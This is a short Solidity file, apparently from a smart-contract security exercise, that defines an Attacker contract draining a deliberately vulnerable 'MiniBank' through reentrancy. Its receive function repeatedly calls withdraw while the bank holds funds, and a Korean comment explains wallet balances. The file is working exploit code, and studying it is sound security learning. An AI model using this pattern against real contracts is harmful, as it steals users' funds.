// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {MiniBank} from "../src/VulnerableBank.sol";

contract Attacker {
  MiniBank public target;

  constructor(MiniBank _target) {
    target = _target;
  }

  function attack() payable external {
    target.deposit{value: 1 ether}();
    target.withdraw(1 ether);
  }

  receive() external payable {
    if(address(target).balance >= 1 ether){
      target.withdraw(1 ether);
    }
    // 은행 주소라는건 은행의 지갑. alice의 지갑에서 은행의 지갑으로 옮겨가는건 이더리움에서 수행하는거고 은행 이라고 만든 컨트랙트에서는 컨트랙트의 값만(balances[msg.sender]) 조정된거다
  }
}